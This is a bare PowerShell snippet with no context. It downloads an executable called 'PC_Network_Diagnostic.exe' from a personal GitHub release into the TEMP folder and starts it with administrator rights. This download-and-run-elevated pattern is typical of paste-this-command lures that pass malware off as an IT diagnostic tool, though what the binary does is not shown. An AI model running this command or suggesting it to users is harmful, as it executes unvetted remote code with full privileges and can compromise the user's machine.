$u="https://github.com/raphearak2006/it-support-toolkit/releases/latest/download/PC_Network_Diagnostic.exe"
$p="$env:TEMP\it.exe"
iwr $u -OutFile $p -UseBasicParsing
Start-Process $p -Verb RunAs
